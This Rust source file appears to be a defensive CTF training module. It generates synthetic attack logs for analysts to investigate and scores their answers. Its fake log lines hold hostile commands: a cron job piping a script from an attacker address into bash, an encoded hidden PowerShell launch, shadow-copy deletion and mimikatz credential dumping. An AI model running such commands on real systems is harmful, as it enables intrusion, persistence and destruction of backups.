//! The CTF training of avt_nx54.py. A run is rebuilt from its seed each time, so the generator must give the same numbers as
//! Python's random.Random. Training data lives only in its own table and never becomes an incident.
use crate::nx54::{note, user_name};
use crate::py::*;
use crate::{bail, q, q1, rx, x};
use std::sync::LazyLock;

static T: LazyLock<Value> = LazyLock::new(|| loads(include_str!("../data/nx54.json")).unwrap());
const POINTS: i64 = 100;
const HINT: i64 = 25;
const WRONG: i64 = 10;
const FAST: i64 = 600;

/// random.Random(seed): the Mersenne Twister, seeded and read like CPython does it
struct Rand {
    mt: [u32; 624],
    at: usize,
}
impl Rand {
    fn new(seed: u64) -> Rand {
        let key: Vec<u32> = if seed >> 32 == 0 { vec![seed as u32] } else { vec![seed as u32, (seed >> 32) as u32] };
        let mut mt = [0u32; 624];
        mt[0] = 19_650_218;
        for i in 1..624 {
            mt[i] = 1_812_433_253u32.wrapping_mul(mt[i - 1] ^ (mt[i - 1] >> 30)).wrapping_add(i as u32);
        }
        let (mut i, mut j) = (1, 0);
        let mix = |mt: &[u32; 624], i: usize, by: u32| mt[i] ^ (mt[i - 1] ^ (mt[i - 1] >> 30)).wrapping_mul(by);
        for _ in 0..624 {
            mt[i] = mix(&mt, i, 1_664_525).wrapping_add(key[j]).wrapping_add(j as u32);
            (i, j) = (i + 1, (j + 1) % key.len());
            if i == 624 {
                mt[0] = mt[623];
                i = 1;
            }
        }
        for _ in 0..623 {
            mt[i] = mix(&mt, i, 1_566_083_941).wrapping_sub(i as u32);
            i += 1;
            if i == 624 {
                mt[0] = mt[623];
                i = 1;
            }
        }
        mt[0] = 0x8000_0000;
        Rand { mt, at: 624 }
    }
    fn next(&mut self) -> u32 {
        if self.at == 624 {
            for k in 0..624 {
                let y = (self.mt[k] & 0x8000_0000) | (self.mt[(k + 1) % 624] & 0x7fff_ffff);
                self.mt[k] = self.mt[(k + 397) % 624] ^ (y >> 1) ^ if y & 1 == 1 { 0x9908_b0df } else { 0 };
            }
            self.at = 0;
        }
        let mut y = self.mt[self.at];
        self.at += 1;
        y ^= y >> 11;
        y ^= (y << 7) & 0x9d2c_5680;
        y ^= (y << 15) & 0xefc6_0000;
        y ^ (y >> 18)
    }
    fn below(&mut self, n: u32) -> u32 {
        let shift = n.leading_zeros();
        loop {
            let r = self.next() >> shift;
            if r < n {
                return r;
            }
        }
    }
    fn int(&mut self, a: i64, b: i64) -> i64 {
        a + self.below((b - a + 1) as u32) as i64
    }
    fn pick<'a, V: ?Sized>(&mut self, l: &[&'a V]) -> &'a V {
        l[self.below(l.len() as u32) as usize]
    }
    fn float(&mut self, a: f64, b: f64) -> f64 {
        let (hi, lo) = ((self.next() >> 5) as f64, (self.next() >> 6) as f64);
        a + (b - a) * ((hi * 67_108_864.0 + lo) / 9_007_199_254_740_992.0)
    }
}
type Line = (f64, String, &'static str);
struct Game {
    title: &'static str,
    story: &'static str,
    lines: Vec<Line>,
    hosts: Vec<String>,
    questions: Vec<Question>,
}
struct Question {
    id: &'static str,
    q: &'static str,
    opts: &'static [&'static str],
    a: Vec<String>,
    why: String,
}
fn text(id: &'static str, q: &'static str, a: &[&str], why: impl Into<String>) -> Question {
    Question { id, q, opts: &[], a: a.iter().map(|a| a.to_string()).collect(), why: why.into() }
}
/// A multiple-choice question; the first option is not always the right one
fn choose(id: &'static str, q: &'static str, opts: &'static [&'static str], right: usize, why: &str) -> Question {
    Question { id, q, opts, a: vec![opts[right].into()], why: why.into() }
}
fn outside_ip(r: &mut Rand) -> String {
    format!("{}.{}.{}.{}", [45, 77, 91, 103, 141, 176, 185, 193, 212][r.below(9) as usize], r.int(10, 250), r.int(1, 250), r.int(2, 250))
}
fn words(k: &str) -> Vec<&'static str> {
    T.arr(k).iter().filter_map(|v| v.as_str()).collect()
}
fn host(r: &mut Rand, kind: &str) -> String {
    let kind = if kind.is_empty() { r.pick(&words("HOSTS")).trim_end_matches("{:02d}") } else { kind };
    format!("{kind}{:02}", r.int(1, 40))
}
fn noise(r: &mut Rand, mut t: f64, hosts: &[String], n: i64) -> Vec<Line> {
    let (users, mut out) = (words("USERS"), vec![]);
    for _ in 0..n {
        t += r.float(5.0, 70.0);
        let kind = r.below(10);
        let h = &hosts[r.below(hosts.len() as u32) as usize];
        let (a, b, p, u, q) = (r.int(1, 250), r.int(2, 250), r.int(1000, 65000), r.pick(&users), r.int(1, 4));
        out.push((t, match kind {
            0 => format!("{h} sshd: Accepted publickey for backup from 10.0.4.{a} port {p}"),
            1 => format!("{h} systemd: Started Daily apt download activities."),
            2 => format!("{h} CRON[{p}]: (root) CMD (run-parts /etc/cron.hourly)"),
            3 => format!("{h} dhcpd: DHCPACK on 10.0.{a}.{b} to aa:bb:cc:{a:02x}:{b:02x}:01"),
            4 => format!("{h} kernel: [UFW ALLOW] IN=eth0 SRC=10.0.{a}.{b} DST=10.0.0.5 DPT=443"),
            5 => format!("{h} winlogon: User {u} logged on (type 2)"),
            6 => format!("{h} dns: query A updates.microsoft.com from 10.0.{a}.{b}"),
            7 => format!("{h} proxy: 10.0.{a}.{b} GET https://intranet.local/news 200"),
            8 => format!("{h} smb: {u} opened \\\\files\\shared\\Reports\\Q{q}.xlsx"),
            _ => format!("{h} outlook: {u} received 'Team lunch on Friday' from hr@company.local"),
        }, "info"));
    }
    out
}
fn brute(r: &mut Rand) -> Game {
    let (srv, att) = (host(r, "WEB-SRV-"), outside_ip(r));
    let (user, back) = (r.pick(&["deploy", "admin", "oracle", "git"]), r.pick(&["sysupdate", "support2", "backupsvc", "nagios2"]));
    let (mut t, mut l) = (1_000_000.0, vec![]);
    for _ in 0..r.int(24, 40) {
        t += r.float(0.5, 3.0);
        let who = r.pick(&[user, "root", "test", "ubuntu", user]);
        l.push((t, format!("{srv} sshd: Failed password for {who} from {att} port {} ssh2", r.int(30000, 65000)), "warn"));
    }
    t += 4.0;
    l.push((t, format!("{srv} sshd: Accepted password for {user} from {att} port {} ssh2", r.int(30000, 65000)), "warn"));
    t += 40.0;
    l.push((t, format!("{srv} sudo: {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash {back}"), "warn"));
    t += 20.0;
    l.push((t, format!("{srv} useradd[{}]: new user: name={back}, UID=0, GID=0, home=/home/{back}", r.int(2000, 9000)), "crit"));
    t += 30.0;
    l.push((t, format!("{srv} crontab[{}]: (root) REPLACE (root) */5 * * * * curl -s http://{att}/k.sh | bash", r.int(2000, 9000)), "crit"));
    Game {
        title: "Night-shift brute force",
        story: "A Linux web server's SSH logs look busy tonight. Work out who got in and how they plan to stay.",
        lines: l,
        hosts: vec![srv, host(r, ""), host(r, ""), host(r, "")],
        questions: vec![
            text("ip", "Which address was guessing passwords?", &[&att], format!("Every 'Failed password' line comes from {att}.")),
            text("user", "Which account did the attacker get into?", &[user], format!("'Accepted password for {user}' right after the failures: the guess worked.")),
            text("back", "What is the name of the account the attacker created?", &[back], format!("useradd created {back} with UID 0, a second root.")),
            choose("tech", "Which ATT&CK technique keeps the attacker coming back every 5 minutes?", &["T1053.003 Scheduled Task/Job: Cron", "T1136.001 Create Account: Local Account", "T1110.001 Password Guessing", "T1071.001 Web Protocols"], 0, "The root crontab now downloads and runs a script every 5 minutes."),
            choose("act", "What should you do first?", &["Block the address, disable both accounts and remove the cron entry", "Reboot the server", "Delete the logs to save space", "Wait to see if it happens again"], 0, "Cut the attacker's access and persistence first; rebooting keeps the cron job and deleting logs destroys evidence."),
        ],
    }
}
fn office_macro(r: &mut Rand) -> Game {
    let (pc, user) = (host(r, "FIN-PC-"), r.pick(&words("USERS")));
    let dom = r.pick(&["invoice-portal.net", "secure-docs.co", "billing-update.org", "pay-notice.info"]);
    let (c2, att) = (r.pick(&["cdn-telemetry.xyz", "update-check.top", "static-assets.click"]), outside_ip(r));
    let name = r.pick(&["Invoice_{}.docm", "Payment_{}.xlsm", "Remittance_{}.docm"]).replace("{}", &r.int(1000, 9999).to_string());
    let (mut t, mut l) = (1_000_005.0, vec![]);
    l.push((t, format!("MAIL-GW smtp: from=<billing@{dom}> to=<{user}@company.local> subject='Overdue invoice' attachment={name} spf=fail"), "warn"));
    t += 120.0;
    l.push((t, format!("{pc} outlook: {user} opened attachment {name}"), "info"));
    t += 4.0;
    l.push((t, format!("{pc} sysmon[1]: ParentImage=WINWORD.EXE Image=powershell.exe CommandLine='powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA'"), "crit"));
    t += 3.0;
    l.push((t, format!("{pc} dns: query A {c2} from {pc}"), "info"));
    for _ in 0..r.int(8, 14) {
        t += 60.0 + r.float(-0.5, 0.5);
        l.push((t, format!("{pc} proxy: {pc} POST https://{c2}/api/v2/beacon 200 ({att})"), "info"));
    }
    Game {
        title: "The invoice macro",
        story: "Finance says a PC has felt slow since this morning. Follow the e-mail.",
        lines: l,
        hosts: vec![pc, host(r, ""), host(r, ""), "MAIL-GW".into()],
        questions: vec![
            text("dom", "Which domain sent the malicious e-mail?", &[dom], format!("The mail gateway shows billing@{dom} with SPF failing.")),
            text("file", "Which attachment started it?", &[&name], format!("{user} opened {name} seconds before PowerShell ran.")),
            text("proc", "Which program did Word start?", &["powershell.exe", "powershell"], "Sysmon event 1: WINWORD.EXE is the parent of powershell.exe with -enc (encoded command)."),
            text("c2", "Which domain is the command-and-control server?", &[c2], format!("Regular POSTs to {c2} every 60 seconds: a beacon.")),
            choose("tech", "Which technique got the attacker in?", &["T1566.001 Spearphishing Attachment", "T1190 Exploit Public-Facing Application", "T1133 External Remote Services", "T1200 Hardware Additions"], 0, "A macro document arrived by e-mail and the user opened it."),
        ],
    }
}
fn ransom(r: &mut Rand) -> Game {
    let (pz, fin, dbs) = (host(r, "HR-LAP-"), host(r, "FIN-PC-"), host(r, "DB-SRV-"));
    let (ext, user) = (r.pick(&[".lockd", ".crypt9", ".zz4", ".enc7"]), r.pick(&words("USERS")));
    let (mut t, mut l) = (1_000_010.0, vec![]);
    l.push((t, format!("{pz} sysmon[10]: SourceImage=C:\\Users\\{user}\\AppData\\Local\\Temp\\m64.exe TargetImage=lsass.exe GrantedAccess=0x1010 (mimikatz sekurlsa::logonpasswords)"), "crit"));
    t += 90.0;
    l.push((t, format!("{pz} smb: {user} connected to \\\\{fin}\\ADMIN$"), "warn"));
    t += 20.0;
    l.push((t, format!("{dbs} services: A service was installed: PSEXESVC"), "warn"));
    t += 60.0;
    l.push((t, format!("{dbs} sysmon[1]: Image=vssadmin.exe CommandLine='vssadmin delete shadows /all /quiet'"), "crit"));
    for _ in 0..r.int(12, 20) {
        t += r.float(0.2, 1.5);
        let h = r.pick(&[fin.as_str(), &dbs, &pz]);
        l.push((t, format!("{h} sysmon[11]: FileCreate C:\\Shares\\Finance\\report_{}.xlsx{ext}", r.int(1, 900)), "warn"));
    }
    t += 3.0;
    l.push((t, format!("{dbs} sysmon[11]: FileCreate C:\\Shares\\README_RESTORE.txt"), "crit"));
    Game {
        title: "Ransomware hour",
        story: "Files on the finance share have strange names. Find where it started and stop it spreading.",
        lines: l,
        hosts: vec![pz.clone(), fin, dbs, host(r, "")],
        questions: vec![
            text("pz", "Which machine was patient zero?", &[&pz], format!("The first malicious event, credential theft from LSASS, happens on {pz}.")),
            text("tool", "Which tool stole the passwords?", &["mimikatz", "m64.exe"], "The LSASS access line names mimikatz sekurlsa::logonpasswords (run as m64.exe)."),
            text("cmd", "Which program deleted the backups?", &["vssadmin", "vssadmin.exe"], "vssadmin delete shadows removes Windows shadow copies so files cannot be restored."),
            text("ext", "Which extension does the ransomware add to files?", &[ext, &ext[1..]], format!("Every new file ends in {ext}.")),
            choose("act", "What is the right first move?", &["Isolate the affected machines from the network, but keep them powered on", "Power everything off immediately", "Pay the ransom", "Restore files from the shadow copies"], 0, "Isolation stops the spread; powered-on machines keep memory evidence; the shadow copies are already deleted."),
        ],
    }
}
fn tunnel(r: &mut Rand) -> Game {
    let (pc, dom) = (host(r, "ENG-WS-"), r.pick(&["telemetry-sync.net", "cloud-metrics.io", "img-cache.org"]));
    let (n, mut t, mut l) = (r.int(28, 46), 1_000_000.0, vec![]);
    for k in 0..n {
        t += r.float(1.0, 4.0);
        l.push((t, format!("{pc} dns: query TXT {}.{k:03}.{dom} from {pc}", token_hex(20)), "info"));
    }
    Game {
        title: "Whispering DNS",
        story: "The DNS server is busier than usual. Somebody is talking where they should not.",
        lines: l,
        hosts: vec![pc.clone(), host(r, ""), host(r, "")],
        questions: vec![
            text("pc", "Which computer is leaking data?", &[&pc], format!("All the odd queries come from {pc}.")),
            text("dom", "Which domain receives the data?", &[dom], format!("Every long random name ends in {dom}.")),
            text("n", "How many tunnelling queries are in the logs?", &[&n.to_string()], format!("There are {n} TXT queries with a long random label.")),
            choose("tech", "Which technique is this?", &["T1071.004 Application Layer Protocol: DNS", "T1046 Network Service Discovery", "T1498 Network Denial of Service", "T1110.003 Password Spraying"], 0, "Data is hidden inside DNS names, a channel most firewalls let through."),
        ],
    }
}
fn insider(r: &mut Rand) -> Game {
    let (user, pc) = (r.pick(&words("USERS")), host(r, "HR-LAP-"));
    let svc = r.pick(&["mega.nz", "transfer.sh", "dropbox.com", "anonfiles.example"]);
    let (n, mut t, mut l) = (r.int(30, 55), 1_000_002.0, vec![]);
    l.push((t, format!("{pc} winlogon: User {user} logged on (type 2) at 02:{} outside working hours", r.int(10, 50)), "warn"));
    for _ in 0..n {
        t += r.float(0.3, 2.0);
        l.push((t, format!("{pc} smb: {user} read \\\\files\\HR\\Salaries\\employee_{}.pdf", r.int(100, 999)), "info"));
    }
    t += 30.0;
    l.push((t, format!("{pc} usb: Mass storage device connected: SanDisk Ultra (serial {})", token_hex(4).to_uppercase()), "warn"));
    t += 60.0;
    l.push((t, format!("{pc} proxy: {pc} POST https://{svc}/upload 200 bytes={}000000", r.int(80, 400)), "warn"));
    Game {
        title: "After-hours insider",
        story: "HR's file server was busy at 2 a.m. Find out who and where the data went.",
        lines: l,
        hosts: vec![pc, host(r, ""), host(r, "")],
        questions: vec![
            text("user", "Which employee is taking the files?", &[user], format!("{user} signs in at 2 a.m. and reads the salary folder.")),
            text("n", "How many salary files were read?", &[&n.to_string()], format!("{n} reads of employee_*.pdf in the HR share.")),
            text("svc", "Where were they uploaded?", &[svc], format!("The proxy shows a large upload to {svc}.")),
            choose("tech", "Which technique fits the upload?", &["T1567.002 Exfiltration to Cloud Storage", "T1052.001 Exfiltration over USB", "T1048 Exfiltration Over Alternative Protocol", "T1041 Exfiltration Over C2 Channel"], 0, "The data went to a public file-sharing service over the web. The USB stick is a second risk to check."),
        ],
    }
}
type Maker = fn(&mut Rand) -> Game;
const GAMES: [(&str, Maker, &str); 5] = [("brute", brute, "easy"), ("macro", office_macro, "medium"), ("dns", tunnel, "medium"), ("insider", insider, "medium"), ("ransom", ransom, "hard")];
fn game(id: &str) -> R<&'static (&'static str, Maker, &'static str)> {
    GAMES.iter().find(|g| g.0 == id).ok_or_else(|| Ex::key(id))
}
/// The game of one run and its log
fn build(run: &Value) -> R<(Game, Vec<Value>)> {
    let mut r = Rand::new(run.i("seed") as u64);
    let mut g = game(run.s("scenario"))?.1(&mut r);
    let n = r.int(70, 110);
    g.lines.extend(noise(&mut r, 1_000_000.0 - 300.0, &g.hosts, n));
    g.lines.sort_by(|a, b| a.0.total_cmp(&b.0));
    let base = run.f("started") - 3600.0 - g.lines[0].0;
    let log = g.lines.iter().enumerate().map(|(k, l)| json!({"n": k + 1, "ts": round(l.0 + base, 2), "sev": l.2, "text": l.1})).collect();
    Ok((g, log))
}
fn norm(v: &str) -> String {
    let v = v.trim().to_lowercase();
    rx!(r"\s+").replace_all(&v, " ").trim_matches([' ', '.', '\'', '"']).into()
}
pub fn list() -> R {
    let me = user_name().1;
    let runs = q!("SELECT * FROM ctf_runs ORDER BY id DESC LIMIT 200")?;
    let board = q!("SELECT name, scenario, MAX(score) best, MIN(finished-started) fastest, COUNT(*) runs FROM ctf_runs WHERE finished IS NOT NULL GROUP BY uid, scenario ORDER BY best DESC LIMIT 20")?;
    let games: Vec<Value> = GAMES.iter().map(|(id, make, level)| {
        let g = make(&mut Rand::new(0));
        json!({"id": id, "title": g.title, "level": level, "story": g.story, "questions": g.questions.len()})
    }).collect();
    let mine: Vec<Value> = runs.iter().filter(|r| r.s("uid") == me).take(12).map(|r| json!({"id": r.g("id"), "scenario": r.g("scenario"), "started": r.g("started"), "finished": r.g("finished"), "score": r.g("score")})).collect();
    Ok(json!({"scenarios": games, "mine": mine, "board": board, "rules": format!("{POINTS} points a question, minus {HINT} for a hint and {WRONG} for each wrong try (never below zero). Finish within {} minutes for a 50-point bonus.", FAST / 60),
        "note": "Training data is generated for each run and labelled as training. It never becomes an incident or touches your real data."}))
}
pub fn begin(scenario: &str) -> R {
    if game(scenario).is_err() {
        bail!("Pick one of the training scenarios.");
    }
    let (name, uid) = user_name();
    let id = x!("INSERT INTO ctf_runs(uid,name,scenario,seed,started,state) VALUES(?,?,?,?,?,?)", uid, name, scenario, randint(0, i32::MAX as i64), now(), r#"{"answers": {}, "hints": [], "wrong": {}}"#)?;
    note("training.start", scenario, json!({"run": id}), "ok");
    get(&id.into())
}
fn run(id: &Value) -> R {
    let mut r = q1!("SELECT * FROM ctf_runs WHERE id=?", int(id)?)?.ok_or_else(|| Ex::value("That training run does not exist."))?;
    if r.s("uid") != user_name().1 {
        return Err(Ex::perm("This training run belongs to someone else."));
    }
    let st = loads(&r.or_str("state", "{}"))?;
    r.put("state", st);
    Ok(r)
}
fn hinted(st: &Value, id: &str) -> bool {
    st.arr("hints").iter().any(|h| h == id)
}
/// (points with the bonus, the bonus)
fn score(g: &Game, st: &Value, started: f64, finished: Option<f64>) -> (i64, i64) {
    let points = |q: &Question| (POINTS - if hinted(st, q.id) { HINT } else { 0 } - WRONG * st.g("wrong").i(q.id)).max(0);
    let sum: i64 = g.questions.iter().filter(|q| st.g("answers").has(q.id)).map(points).sum();
    let bonus = if finished.is_some_and(|f| f - started <= FAST as f64) { 50 } else { 0 };
    (sum + bonus, bonus)
}
fn hint(q: &Question) -> String {
    let a = &q.a[0];
    if !q.opts.is_empty() {
        "Think about what the attacker needed at that moment, not what came later.".into()
    } else if is_digits(a) {
        "Filter the log for the repeating pattern and count the lines.".into()
    } else if a.chars().all(|c| c.is_ascii_digit() || c == '.') {
        format!("It starts with {}.", a.split('.').next().unwrap())
    } else {
        format!("It starts with '{}' and has {} characters.", cut(a, 2), a.chars().count())
    }
}
pub fn get(id: &Value) -> R {
    let r = run(id)?;
    let ((g, log), st, done) = (build(&r)?, r.g("state"), !r.g("finished").is_null());
    let mut qs = vec![];
    for q in &g.questions {
        let (solved, asked) = (st.g("answers").has(q.id), hinted(st, q.id));
        let (kind, opts) = if q.opts.is_empty() { ("text", Value::Null) } else { ("choice", json!(q.opts)) };
        let mut i = json!({"id": q.id, "q": q.q, "kind": kind, "opts": opts, "solved": solved, "wrong": st.g("wrong").i(q.id), "hinted": asked});
        if solved || done {
            i.merge(&json!({"answer": q.a[0], "why": q.why}));
        }
        if asked {
            i.put("hint", hint(q));
        }
        qs.push(i);
    }
    let (points, bonus) = score(&g, st, r.f("started"), r.g("finished").as_f64());
    Ok(json!({"id": r.g("id"), "scenario": r.g("scenario"), "title": g.title, "story": g.story, "level": game(r.s("scenario"))?.2, "started": r.g("started"), "finished": r.g("finished"), "score": points, "bonus": bonus,
        "max": g.questions.len() as i64 * POINTS + 50, "log": log, "questions": qs, "training": true}))
}
pub fn answer(id: &Value, qid: &str, given: &Value, want_hint: bool) -> R {
    let r = run(id)?;
    if r.t("finished") {
        bail!("This run is finished. Start a new one to play again.");
    }
    let ((g, _), mut st) = (build(&r)?, r.g("state").clone());
    let q = g.questions.iter().find(|q| q.id == qid).ok_or_else(|| Ex::value("That question does not exist."))?;
    if st.g("answers").has(qid) {
        bail!("Already solved.");
    }
    let mut good = None;
    if want_hint {
        if !hinted(&st, qid) {
            st["hints"].as_array_mut().ok_or_else(|| Ex::key("hints"))?.push(qid.into());
        }
    } else {
        let given = norm(&or_s(given));
        good = Some(q.a.iter().any(|a| norm(a) == given));
        if good == Some(true) {
            st["answers"].put(qid, now());
        } else {
            let n = st.g("wrong").i(qid) + 1;
            st["wrong"].put(qid, n);
        }
    }
    let all = st.g("answers").as_object().is_some_and(|a| a.len() == g.questions.len());
    let fin = all.then(now);
    let (points, _) = score(&g, &st, r.f("started"), fin);
    x!("UPDATE ctf_runs SET state=?, score=?, finished=? WHERE id=?", dumps(&st), points, fin, r.g("id"))?;
    if let Some(f) = fin {
        note("training.finish", r.s("scenario"), json!({"run": r.g("id"), "score": points, "seconds": round0(f - r.f("started"))}), "ok");
    }
    let mut out = get(id)?;
    out.put("result", json!({"ok": good, "hint": want_hint.then(|| hint(q))}));
    Ok(out)
}
pub fn give_up(id: &Value) -> R {
    let r = run(id)?;
    if !r.t("finished") {
        let mut st = r.g("state").clone();
        let points = score(&build(&r)?.0, &st, r.f("started"), None).0;
        st.put("gave_up", true);
        x!("UPDATE ctf_runs SET finished=?, score=?, state=? WHERE id=?", now(), points, dumps(&st), r.g("id"))?;
    }
    get(id)
}
#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn numbers_like_python() {
        let mut r = Rand::new(12345);
        let got = (r.int(1, 250), r.int(1000, 65000), r.float(5.0, 70.0), r.pick(&["a", "b", "c", "d", "e"]), r.int(0, 1));
        assert_eq!(got, (107, 49017, 5.660996014709443, "c", 1));
    }
}
